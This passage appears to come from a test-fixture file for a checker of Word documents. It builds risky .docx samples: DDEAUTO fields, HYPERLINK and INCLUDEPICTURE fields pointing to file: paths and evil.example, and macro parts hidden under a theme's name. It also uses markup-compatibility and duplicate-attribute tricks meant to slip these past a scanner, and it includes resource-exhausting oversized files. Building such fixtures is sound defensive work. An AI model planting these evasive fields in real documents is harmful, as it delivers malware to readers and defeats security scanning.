  w('DDEAUTO in a part of another folder', loose('customXml/item9.xml', field(DDE)), 'RISKY'), w('DDEAUTO in a part nothing points to, .XML in capitals', loose('other/LOOSE.XML', field(DDE)), 'RISKY'),
  ...['&quot;file:///c:/a.exe&quot;', '&quot;\\\\\\\\evil.example\\\\a&quot;', 'c:\\\\a.exe', '&quot;javascript:a&quot;', '&quot;marigold.example&quot;', '\\l &quot;a&quot; &quot;file:///c:/a.exe&quot;', '&quot;https://marigold.example&quot; &quot;file:///c:/a.exe&quot;', '\\o &quot;tip&quot; &quot;file:///c:/a.exe&quot;'].map((a) => w(`HYPERLINK ${a}`, { more: p(field(` HYPERLINK ${a} `)) }, 'RISKY')),
  w('HYPERLINK to file: in pieces', { more: p(field([' HYPERLINK &quot;fi', 'le:///c:/a.exe&quot; '])) }, 'RISKY'),
];

/** Harmless code that Word throws away, in front of the code Word follows: joined, the field seems to start with PAGE. */
const MC = 'xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006" xmlns:x="urn:made-up" mc:Ignorable="x"';
const doc = (inner: string): Word => ({ main: `${HEAD}<w:document ${NS} ${MC}><w:body>${TEXT}${inner}</w:body></w:document>` });
const whole = (codes: string) => p(`${mark('begin')}${codes}${mark('separate')}${t('x')}${mark('end')}`);
const either = (choice: string, fallback: string) => `<mc:AlternateContent><mc:Choice Requires="x">${choice}</mc:Choice><mc:Fallback>${fallback}</mc:Fallback></mc:AlternateContent>`;
const OK = code(' PAGE ');
/** One field mark with two kinds: one Word skips, and its own. */
const two = (skipped: string, own: string) => `<w:r><w:fldChar x:fldCharType="${skipped}" w:fldCharType="${own}"/></w:r>`;
const JOINED: [string, (c: string) => string][] = [
  ['in the Fallback, harmless code in the Choice', (c) => whole(either(OK, code(c)))], ['in the Choice, harmless code before it in the Fallback of another', (c) => whole(either('', OK) + either(code(c), ''))],
  ['after harmless code in a Choice', (c) => whole(either(OK, '') + code(c))], ['after harmless code in an element Word ignores', (c) => whole(`<x:a>${OK}</x:a>${code(c)}`)],
  ['after harmless code in an ignored element in the same run', (c) => whole(`<w:r><x:a><w:instrText> PAGE </w:instrText></x:a><w:instrText>${c}</w:instrText></w:r>`)],
  ['after harmless code in x:instrText', (c) => whole(`<w:r><x:instrText> PAGE </x:instrText></w:r>${code(c)}`)], ['after harmless code in w:INSTRTEXT', (c) => whole(`<w:r><w:INSTRTEXT> PAGE </w:INSTRTEXT></w:r>${code(c)}`)],
  ['after harmless code whose w: is not Word\'s', (c) => whole(`<w:r xmlns:w="urn:made-up"><w:instrText> PAGE </w:instrText></w:r>${code(c)}`)],
  ['after harmless code that is deleted', (c) => whole(`<w:del w:id="1" w:author="a">${code(' PAGE ', 'delInstrText')}</w:del>${code(c)}`)], ['after harmless code that was moved away', (c) => whole(`<w:moveFrom w:id="1" w:author="a">${OK}</w:moveFrom>${code(c)}`)],
  ['in w:fldSimple, x:instr in front', (c) => p(`<w:fldSimple x:instr=" PAGE " w:instr="${c}">${t('x')}</w:fldSimple>`)], ['in w:fldSimple, w:INSTR in front', (c) => p(`<w:fldSimple w:INSTR=" PAGE " w:instr="${c}">${t('x')}</w:fldSimple>`)],
];
const FOLLOWED: [string, string][] = [['HYPERLINK to file:', ' HYPERLINK &quot;file:///c:/a.exe&quot; '], ['INCLUDEPICTURE', ' INCLUDEPICTURE &quot;https://evil.example/a.png&quot; \\d '], ['DDEAUTO', DDE]];
const REL = (attrs: string): Word => ({ more: goto(t('x'), 'r:id="rId40"'), links: [`<Relationship xmlns:x="urn:x" ${attrs}/>`] });
const LINK = `Type="${R}/hyperlink"`; const EVIL = 'Target="file:///c:/a.exe"'; const FINE = 'https://marigold.example';
export const DECOYS: Bad[] = [
  ...FOLLOWED.flatMap(([n, c]) => JOINED.map(([how, f]) => w(`${n} ${how}`, doc(f(c)), 'RISKY'))),
  w('DDEAUTO in a header, harmless code in the Choice', { links: [rel('rId27', 'header', 'header1.xml')], parts: [{ name: 'word/header1.xml', body: `${HEAD}<w:hdr ${NS} ${MC}>${whole(either(OK, code(DDE)))}</w:hdr>`, type: typeOf('header') }] }, 'RISKY'),
  w('a field whose kind stands there twice', doc(p(`${mark('begin')}${OK}<w:r><w:fldChar x:fldCharType="separate" w:fldCharType="begin"/></w:r>${code(DDE)}${mark('end')}${mark('end')}`)), 'RISKY'),
  // Word: three fields begin, the third is DDEAUTO. The x: kinds, which Word skips: the second field ends, so the code looks like the rest of the first one.
  w('DDEAUTO hidden by a second kind that Word skips', doc(p(mark('begin') + OK + mark('begin') + OK + two('end', 'begin') + code(DDE) + two('begin', 'end') + OK + two('end', 'end') + mark('end'))), 'RISKY'),
  w('a link with x:Target in front of Target', REL(`Id="rId40" ${LINK} x:Target="${FINE}" ${EVIL} TargetMode="External"`), 'RISKY'), w('a link with target in front of Target', REL(`Id="rId40" ${LINK} target="${FINE}" ${EVIL} TargetMode="External"`), 'RISKY'),
  w('a link with x:Type in front of Type', REL(`Id="rId40" x:Type="${R}/hyperlink" Type="${R}/image" Target="${FINE}/a.png" TargetMode="External"`), 'RISKY'),
  w('a link with x:TargetMode in front of TargetMode', REL(`Id="rId40" x:TargetMode="Internal" Type="${R}/image" Target="a.png" TargetMode="External"`), 'RISKY'),
  w('a picture from the web, its link with x:Id in front of Id', { more: blip('r:embed="rId40"'), links: [`<Relationship xmlns:x="urn:x" x:Id="rId41" Id="rId40" ${LINK} Target="${FINE}/a.png" TargetMode="External"/>`] }, 'RISKY'),
  w('macros under the name of a theme, x:ContentType in front of ContentType', { parts: [{ name: 'word/theme/theme9.xml', body: '<a/>', type: `application/xml" xmlns:x="urn:x` }], swap: { '[Content_Types].xml': `${HEAD}<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types" xmlns:x="urn:x"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Default Extension="png" ContentType="image/png"/><Override PartName="/word/document.xml" ContentType="${MAIN}"/><Override PartName="/word/theme/theme9.xml" x:ContentType="application/xml" ContentType="application/vnd.ms-office.vbaProject"/></Types>` } }, 'RISKY'),
  w('HYPERLINK whose address comes from a field inside it', { more: whole(`${code(' HYPERLINK ')}${field(' REF a ', 'file:///c:/a.exe')}`) }, 'RISKY'), w('HYPERLINK that names only a tip, a field inside it', { more: whole(`${code(' HYPERLINK \\o &quot;https://marigold.example&quot; ')}${field(' REF a ', 'file:///c:/a.exe')}`) }, 'RISKY'),
  w('HYPERLINK with an empty place', { more: p(field(' HYPERLINK \\l &quot;&quot; ')) }, 'RISKY'), w('HYPERLINK that names nothing, in w:fldSimple', { more: p(simple(' HYPERLINK ')) }, 'RISKY'),
];
const box = (n: string) => p(`<w:r>${either(`<w:drawing><w:txbxContent>${p(field(' PAGE ', n))}</w:txbxContent></w:drawing>`, `<w:pict><v:shape><v:textbox><w:txbxContent>${p(field(' PAGE ', n))}</w:txbxContent></v:textbox></v:shape></w:pict>`)}</w:r>`);
const gone = (el: string, how: string) => p(`<w:${el} w:id="1" w:author="a">${mark('begin')}${code(' PAGE ', how)}${mark('separate')}${mark('end')}</w:${el}>`);
/** Honest files that look a little like the ones above: a check that is too strict refuses them. */
export const GOOD_FIELDS: Good[] = [
  { name: 'a page number in a text box, written both ways, as Word does', bytes: () => word(doc(box('1'))), words: SICK_LINES },
  { name: 'fields deleted whole, moved whole and added whole', bytes: () => word(doc(gone('del', 'delInstrText') + gone('moveFrom', 'instrText') + gone('moveTo', 'instrText') + gone('ins', 'instrText'))), words: SICK_LINES },
  { name: 'a field in a link, in a content control and in a smart tag, its code in pieces', bytes: () => word(doc(goto(field([' PAGE', 'REF a ']), 'w:anchor="a"') + `<w:sdt><w:sdtContent>${p(field([' DA', 'TE ']))}</w:sdtContent></w:sdt>` + p(`<w:smartTag>${field(' TIME ')}</w:smartTag>`))), words: SICK_LINES },
  { name: 'a contents list in a content control, its lines in links', bytes: () => word(doc(`<w:sdt><w:sdtContent>${p(mark('begin') + code(' TOC \\o ') + mark('separate') + `<w:hyperlink w:anchor="a">${t('One')}${field(' PAGEREF a \\h ', '2')}</w:hyperlink>`)}${p(mark('end'))}</w:sdtContent></w:sdt>`)), words: SICK_LINES },
  { name: 'a field with one piece of its code in added text and one in a content control', bytes: () => word(doc(p(`${mark('begin')}${code(' PAG')}<w:ins>${code('EREF ')}</w:ins><w:sdt><w:sdtContent>${code('a ')}</w:sdtContent></w:sdt>${mark('separate')}${t('1')}${mark('end')}`))), words: SICK_LINES },
  { name: 'Word\'s own names under another prefix all through', bytes: () => word({ main: body(TEXT + p(field(' PAGE '))).replaceAll('<w:', '<n:').replaceAll('</w:', '</n:').replace(/ w:/g, ' n:').replace('xmlns:w=', 'xmlns:n=') }), words: SICK_LINES },
];

/** Files as large as they may be, made to be slow or heavy to read (the five "size and spelling" files of the CV card's reviews, made again). Kept or refused is both safe; the check must end. */
export const SLOW_WORD: [string, () => Buffer][] = [
  ['attributes, 1.4 million on one element', () => word({ more: `<w:p ${Array.from({ length: 1_400_000 }, (_x, i) => `a${i.toString(20)}=""`).join(' ')}/>` })],
  ['xmlns:a="" 1.5 million times on one element', () => word({ more: `<w:p${' xmlns:a=""'.repeat(1_500_000)}/>` })],
  ['4 million & codes in a field code', () => word({ more: p(field(` HYPERLINK &quot;https://marigold.example/${'&lt;'.repeat(4_000_000)}&quot; `)) })],
  ['4 million & codes in a namespace', () => word({ main: `${HEAD}<w:document ${NS} xmlns:q="${'&lt;'.repeat(4_000_000)}"><w:body>${TEXT}</w:body></w:document>` })],
  ['460 links with ids of 10,000 & codes', () => word({ links: Array.from({ length: 460 }, (_x, i) => out(`${'Ж&lt;'.repeat(5_000)}${i}`, `http://a.example/${i}`)) })],
];

export const SHORT_WORD: Good[] = [
  { name: 'a Word file with 19 letters and digits', bytes: () => word({ main: body(line('abc-def-ghi-j01-234-567-8 !!!!!!!!')) }), hasWords: false },
  { name: 'a Word file with 20 letters and digits', bytes: () => word({ main: body(line('abcdefghij0123456789')) }), words: ['abcdefghij0123456789'] },
];
/** A Word file with `n` numbered lines; each line holds a two byte and a three byte letter. */
export const longWord = (n: number) => word({ main: body(Array.from({ length: n }, (_x, i) => line(`Line ${i} né – ${noise(24, i + 1).toString('hex')}`)).join('')) });
/** A Word file whose words are one unbroken row of three byte letters: there is no space to cut at. */
export const oneWord = (letters: number) => word({ main: body(line('x' + '–é€'.repeat(letters / 3))) });
export { zip };
